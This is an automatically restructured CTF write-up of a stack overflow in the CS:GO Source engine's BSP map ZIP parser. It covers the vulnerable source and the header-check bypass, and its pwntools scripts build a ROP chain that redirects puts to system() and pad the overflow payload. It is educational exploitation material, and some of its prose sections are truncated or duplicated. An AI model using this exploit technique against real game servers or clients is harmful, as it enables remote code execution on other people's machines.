# P90 Rush B - PWN - Real World CTF Qualifiers 2018

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0363C46EA0D06A96`
> Repository: perfectblue/ctf-writeups
> Original path: 2018/RealWorldCTF-2018/P90_Rush_B/README.md
> Source: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/RealWorldCTF-2018/P90_Rush_B/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** 2018
**Difficulty:** 

## Description

The challenge description / readme file suggests that we have to somehow exploit the way CS:GO handles it's maps to achieve code execution.

## Concept

Now that we are past the PK56 header validations, we can try overflowing tmpString with a large string! At first, we tried to just add a lot of As and hope for EIP control, but then we noticed that there is a lot of metadata on the stack that is still being used in the function... we thought a little bit and we noticed that the only access to the data stored on the stack is looks like the following (this is an actual example from the binary): (Notice, the access to a stack-address is sometimes also used in the destination of the instruction) So we decided to overwrite everything but the return-address with zeroes, this way we don't crash due to writing/reading from an invalid address! It tur

## Objective

Reproduce the documented solution for P90 Rush B - PWN - Real World CTF Qualifiers 2018 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Recon
- Recon (command 2)
- Finding the new bug - "Source Code" review
- Bypassing all the checks

## Tools

python, pwntools, strings, file

## Phases

### recon: Recon

After reading the readme and the challenge description, we immediately thought of a pretty recent CS:GO vulnerability that was reported to HackerOne. This vulnerability was quite a shortcut for this challenge. It was the exact same type of bug we needed - a bug in the BSP (maps) parser! Unfortunately for us, this bug was fixed already (or was it ..?) by Valve after the original report. We decided to use this bug as our base, and search for vulnerabilities somewhere close to where the fixed one w

```c
struct ZIP_FileHeader
{
	
	unsigned int	signature; //  4 bytes PK12 
	...
	...
	unsigned short	fileNameLength; // file name length 2 bytes 
	...
	...
	// The filename comes right after! (variable size) 
};
```

### recon: Recon (command 2)

After reading the readme and the challenge description, we immediately thought of a pretty recent CS:GO vulnerability that was reported to HackerOne. This vulnerability was quite a shortcut for this challenge. It was the exact same type of bug we needed - a bug in the BSP (maps) parser! Unfortunately for us, this bug was fixed already (or was it ..?) by Valve after the original report. We decided to use this bug as our base, and search for vulnerabilities somewhere close to where the fixed one w

```c
struct ZIP_EndOfCentralDirRecord
{
	
	unsigned int	signature; // 4 bytes PK56
	...
	...
	unsigned short	nCentralDirectoryEntries_Total;	// 2 bytes - A.K.A numFilesInZip
	...
	...
	
};
```

### exploitation: Finding the new bug - "Source Code" review

After reading the leaked source code of Source Engine from 2007, we understood that each BSP has some ZIP files inside, holding the filenames and the filename lengths. There is also another EndOfCentralDirectory ZIP file which indicates that we have reached the end of the BSP file (will be used later). A normal ZIP file has the signature PK12 and an EndOfCentralDirectory ZIP has the signature PK56. Because the original bug was said to be fixed by Valve, we wrongly assumed that the patch was just

```cpp
bool CZipPackFile::Prepare( int64 fileLen, int64 nFileOfs )
{
...
...
1201		ZIP_FileHeader zipFileHeader;
1202 		char filename[MAX_PATH];
1203		// Check for a preload section, expected to be the first file in the zip
1204		zipDirBuff.GetObjects( &zipFileHeader );
1205		zipDirBuff.Get( filename, zipFileHeader.fileNameLength );
1206		filename[zipFileHeader.fileNameLength] = '\0';
...
...
}
```

### exploitation: Bypassing all the checks

So, now that we have found the vulnerability, we have to trigger it to confirm it's actually there! We spent quite some time trying to trigger the vulnerability -- we changed the fileNameLength of the second ZIP file (we identified it's location using the header PK12) in the BSP to something larger, and also made the fileName bigger, but we noticed a few inconsistencies. We noticed that after a certain size, the function fails in the beginning, where it does some checks on the validity of the BS

```cpp
bool CZipPackFile::Prepare( int64 fileLen, int64 nFileOfs )
{
...
...
...
	// Find and read the central header directory from its expected position at end of the file
	bool bCentralDirRecord = false;
	int64 offset = fileLen - sizeof( ZIP_EndOfCentralDirRecord );

	// scan entire file from expected location for central dir
	for ( ; offset >= 0; offset-- )
	{
		ReadFromPack( -1, (void*)&rec, -1, sizeof( rec ), offset );
		m_swap.SwapFieldsToTargetEndian( &rec );
		if ( rec.signature == PKID( 5, 6 ) )
		{
			bCentralDirRecord = true;
			break;
		}
	}

	Assert( bCentralDirRecord );
	if ( !bCentralDirRecord )
	{
		// no zip directory, bad zip
		return false;
	}
```

### analysis: Triggering the vulnerability - 0x41414141 in ?? ()

Now that we are past the PK56 header validations, we can try overflowing tmpString with a large string! At first, we tried to just add a lot of As and hope for EIP control, but then we noticed that there is a lot of metadata on the stack that is still being used in the function... we thought a little bit and we noticed that the only access to the data stored on the stack is looks like the following (this is an actual example from the binary): (Notice, the access to a stack-address is sometimes a

```cpp
...
int numFilesInZip = rec.nCentralDirectoryEntries_Total;

for ( int i = firstFileIdx; i < numFilesInZip; ++i )
{
	...
	// The Get() call is inside this loop.
	...
}
```

**Expected:** return-address with zeroes, this way we don't crash due to writing/reading from an invalid address! It turns out that even overflowing with the zeroes was not enough, and we still crashed :( .

### analysis: Building a ROP chain

The main binary (srcds) is a 32 bit application, which is compiled without PIE nor stack-cookies, and does not have Full Relro enabled. Using this knowledge, we built a ROP chain that achieves an arbitrary add primitive, and adds the offset of system() to puts GOT entry, and then invokes puts("/usr/bin/gnome-calculator") to finally pop a calc :D The following code generates a ROP-chain payload that we can insert in the offset of the return address in order to invoke system("/usr/bin/gnome-calcul

```python
from pwn import *

add_what_where = 0x080488fe 	# add dword ptr [eax + 0x5b], ebx ; pop ebp ; ret
pop_eax_ebx_ebp = 0x080488ff 	# pop eax ; pop ebx ; pop ebp ; ret

putsgot = 0x8049CF8
putsoffset = 0x5fca0
systemoffset = 0x3ada0
putsplt = 0x080485E0

bss = 0x8049d68

command = "/usr/bin/gnome-calculator"

rop = []

for i in range(0, len(command), 4):
	current = int(command[i:][:4][::-1].encode("hex"), 16)
	rop += [pop_eax_ebx_ebp, bss + i - 0x5b, current, bss, add_what_where, bss]

rop += [pop_eax_ebx_ebp, putsgot - 0x5b, 0x100000000 - (putsoffset - systemoffset), bss, add_what_where, bss]
rop += [putsplt, bss, bss, bss]

payload = ""
for i in rop:
	payload += p32(i)

with open('rop', 'wb') as f:
	f.write(payload)

print '[+] Generated ROP.\n'
```

### exploitation: Finalizing the exploit

To finish up the exploit, we just need to overwrite the whole buffer up until the return address with zeroes, and then insert our ROP payload! After inserting our crafted payload, fixing the fileLen, and fileNameLength we can finally execute our code!

```python
from pwn import *

rop = ''

with open('rop', 'r') as f:
	rop = f.read()

payload  = p8(0) * 0x1c0 
payload += rop

with open('payload', 'w') as f:
	f.write(payload)

print '[+] Full payload generated.\n'
```

## Lessons Learned

- We learned a few lessons from this challenge, and we feel like the main one is to not rely on old source code / leaks. We could have saved a lot of time by just opening the binary up in IDA, yet we did not do it immediately which we feel now like we should have.
- Some of you might have noticed, but to those of you who did not: Valve's first "fix" did not actually fix the vulnerability that was reported! It did fix the first occurrence of the Get() call, but not the second one - which was actually the one that was reported!

## Source

- Repository: `perfectblue/ctf-writeups`
- Path: `2018/RealWorldCTF-2018/P90_Rush_B/README.md`
- Commit: `db9b964bf35c210567ea508383e91a9c423adaee`
- URL: https://github.com/perfectblue/ctf-writeups/blob/db9b964bf35c210567ea508383e91a9c423adaee/2018/RealWorldCTF-2018/P90_Rush_B/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
